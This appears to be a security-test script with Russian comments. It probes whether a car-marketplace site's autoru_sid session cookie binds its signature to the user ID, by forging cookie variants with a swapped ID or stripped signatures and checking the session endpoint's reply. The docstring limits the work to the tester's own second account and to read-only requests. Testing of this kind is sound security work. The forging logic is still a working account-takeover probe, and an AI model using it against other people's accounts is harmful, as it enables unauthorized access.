#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""sid_forge.py — проверка целостности сессионного токена autoru_sid.

Гипотеза: если сервер не проверяет подпись (или проверяет без привязки к user_id),
подмена ID внутри cookie даст доступ к другому аккаунту = Account Takeover (Critical).

Тестовая цель — СВОЙ второй аккаунт (168024786), т.е. действия в рамках своих учётных записей.
Только чтение: sessionWithUser. Ничего не меняем на сервере.

Структура sid: <user_id>|<expiry>.<ttl>.<sig1>.<sig2>
"""
import os, re, sys, json, base64
from urllib.parse import quote, unquote

TOOLS = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "_tools")
sys.path.insert(0, TOOLS)
from au_client import Client

TARGET_ID = "168024786"  # наш аккаунт #2 (покупатель)


def variants(sid_raw):
    """Список (метка, новый sid) для проверки. Работаем с РАСКОДИРОВАННЫМ значением."""
    out = []
    sid = unquote(sid_raw)
    if "|" not in sid:
        return out
    uid, rest = sid.split("|", 1)
    # 1. прямая подмена id, подпись оставляем
    out.append(("id_replace_raw", f"{TARGET_ID}|{rest}"))
    # 2. подмена + URL-кодирование (как в настоящей cookie)
    out.append(("id_replace_encoded", quote(f"{TARGET_ID}|{rest}", safe="|.")))
    # 3. если sid был URL-encoded — декодируем, меняем, кодируем
    dec = unquote(sid)
    if dec != sid and "|" in dec:
        d_uid, d_rest = dec.split("|", 1)
        out.append(("decoded_replace", quote(f"{TARGET_ID}|{d_rest}", safe="|.")))
        out.append(("decoded_replace_raw", f"{TARGET_ID}|{d_rest}"))
    # 4. обрезать подпись (некоторые парсеры берут первую часть)
    parts = rest.split(".")
    if len(parts) >= 2:
        out.append(("no_sig1", f"{TARGET_ID}|{parts[0]}.{parts[1]}"))
        out.append(("no_sig_both", f"{TARGET_ID}|{parts[0]}.{parts[1]}."))
    return out


def main():
    c = Client("ACC1", verbose=False)
    base = dict(c.cookies)
    sid = base.get("autoru_sid", "")
    print(f"исходный sid: len={len(sid)}, начинается с {unquote(sid)[:12]}...")

    # контроль: своя сессия
    r = c.post("desktop-lk/sessionWithUser/", {"geo_radius": 100, "geo_id": [47]})
    d = r.json()
    print(f"КОНТРОЛЬ (свой sid): auth={d.get('auth')} id={d.get('id')}\n")
    if d.get("id") != "31715121":
        print("! контроль не прошёл, дальше нельзя"); return

    print(f"{'вариант':22} {'status':8} {'auth':6} {'id':12} вердикт")
    print("-" * 78)
    hit = False
    for label, new_sid in variants(sid):
        ck = dict(base)
        ck["autoru_sid"] = new_sid
        cc = Client("ACC1", verbose=False)
        try:
            rr = cc.post("desktop-lk/sessionWithUser/",
                         {"geo_radius": 100, "geo_id": [47]}, cookie_override=ck)
            dd = rr.json()
        except Exception as e:
            print(f"{label:22} ошибка {type(e).__name__}")
            continue
        got = dd.get("id")
        auth = dd.get("auth")
        if got == TARGET_ID:
            v = "🚨 ATO: токен подделан, чужой аккаунт!"
            hit = True
        elif auth:
            v = f"принят, но id={got} (не цель)"
        else:
            v = "отклонён (подпись проверяется)"
        print(f"{label:22} {rr.status_code:<8} {str(auth):<6} {str(got):<12} {v}")

    print("\n" + "=" * 78)
    if hit:
        print("КРИТИЧНО: user_id в autoru_sid не связан с подписью.")
    else:
        print("Подделка не прошла: sid целостен (подпись привязана к user_id).")
        print("=> вектор ATO через модификацию cookie закрыт.")
    print("=" * 78)


if __name__ == "__main__":
    main()